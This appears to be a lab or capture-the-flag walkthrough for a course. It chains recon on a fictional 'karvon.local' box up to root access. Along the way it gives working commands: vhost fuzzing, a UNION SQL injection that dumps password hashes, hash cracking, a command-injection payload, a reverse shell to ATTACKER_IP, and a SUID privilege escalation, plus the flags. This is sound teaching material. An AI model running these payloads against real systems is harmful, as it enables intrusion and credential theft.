# The Attack Chain — from a bare IP to RCE

This is the required end-to-end chain. Each stage produces exactly what the next
stage needs. Standalone vulnerabilities (V1–V6) are **not** part of this path and
give no help with it.

```
 IP ─▶ domain ─▶ hidden vhost ─▶ secret API key ─▶ staff hash ─▶ password ─▶ ops login ─▶ foothold RCE ─▶ ROOT
      (redirect)  (V7 fuzzing)   (V8 JS deobf)     (V9 UNION)    (V10 crack)            (V11 cmd inj)   (V12 SUID find)
```

This doubles as the script for the required short video.

---

## Stage 0 — Starting point

The attacker is given **only the server's IP**. Add it to `/etc/hosts` as you
discover names. (Examples use `127.0.0.1`; use the real lab IP.)

## Stage 1 — IP → domain

Hitting the bare IP redirects to the company domain:
```bash
curl -s -o /dev/null -w '%{redirect_url}\n' http://127.0.0.1/
# http://karvon.local/
```
Add `127.0.0.1 karvon.local` to your hosts file. You now have the base domain.

## Stage 2 — Discover the hidden services (V7)

Fuzz the `Host` header to find subdomains that are linked nowhere:
```bash
ffuf -u http://127.0.0.1/ -H 'Host: FUZZ.karvon.local' \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fc 302
```
This reveals `staging`, `api` and `ops` (plus the public `blog`, `portal`,
`track`). Add them all to your hosts file. `ops` is a staff login you can't pass
yet; `staging` is a forgotten dashboard; `api` needs a key.

## Stage 3 — Read the obfuscated staging JS (V8)

`staging.karvon.local` loads an obfuscated script. Grab and decode it:
```bash
curl -s -H 'Host: staging.karvon.local' http://127.0.0.1/assets/app.js
echo 'a3J2X2xpdmVfOGYyYTljM2U3YjFkNDA2Zg==' | base64 -d   # krv_live_8f2a9c3e7b1d406f
```
**You get:** the internal API at `/api/v2/shipments` and the header
`X-Api-Key: krv_live_8f2a9c3e7b1d406f`.

## Stage 4 — Dump staff creds via UNION SQLi (V9)

The API's `ref` parameter is injectable. With the key, run a UNION:
```bash
curl -s -H 'Host: api.karvon.local' -H 'X-Api-Key: krv_live_8f2a9c3e7b1d406f' \
  --get http://127.0.0.1/api/v2/shipments \
  --data-urlencode "ref=z' UNION SELECT username,pass_md5,role,'x' FROM staff_users-- -"
```
**You get:** `d.karimov : edd7b161ef6b97f3802683e0bce187db (ops-engineer)`.

## Stage 5 — Crack the weak password (V10)

The hash is unsalted MD5 and the password is weak:
```bash
echo 'edd7b161ef6b97f3802683e0bce187db' > h.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt h.txt   # silkroad
```
**You get:** `d.karimov : silkroad`.

## Stage 6 — Log in and get RCE (V11)

Log in to `ops.karvon.local`, then abuse the "warehouse connectivity check". It
passes your input straight to the shell:
```bash
curl -s -c c.txt -H 'Host: ops.karvon.local' \
  -d 'username=d.karimov&password=silkroad' http://127.0.0.1/login

curl -s -b c.txt -H 'Host: ops.karvon.local' \
  --data-urlencode 'host=127.0.0.1; cat /home/appuser/user.txt' http://127.0.0.1/ping
```
**You get:** `KARVON{f00th0ld_0n_0ps_v1a_cmd_1nj3ct10n}` — the **user flag**, code
execution as the low-priv `appuser`. Upgrade to a reverse shell with the standard
one-liner: `host=127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`.

## Stage 7 — Escalate to root (V12, bonus)

In the reverse shell, enumerate SUID binaries and find the misconfigured `find`:
```bash
find / -perm -4000 -type f 2>/dev/null          # -> /usr/bin/find
find /etc/hostname -exec /bin/sh -p \; -quit    # GTFOBins: root shell
id                                              # -> euid=0(root)
cat /root/root.txt
```
**You get:** `KARVON{k4rv0n_k0rd1m_tuy4l4r1_b0zl4b_k3l4r}` — the **root flag**.
Box fully owned.

> Scope note: Stage 7 (privesc) is beyond the required course topics and is
> included as a bonus. Stages 1–6 are the in-scope recon → RCE chain.

---

## Why each step is required

| Step | Needs from previous step |
|---|---|
| Fuzz vhosts | the base domain (Stage 1) |
| Read staging JS | knowing `staging` exists (Stage 2) |
| Call the API | the API key from the JS (Stage 3) |
| Crack the hash | the hash from the UNION dump (Stage 4) |
| Log into ops | the cracked password (Stage 5) |
| Get foothold RCE | an authenticated ops session (Stage 6) |
| Escalate to root | a shell on the box to find the SUID binary (Stage 7) |

Remove any one step and the chain breaks — which is what makes it a chain rather
than six separate findings.
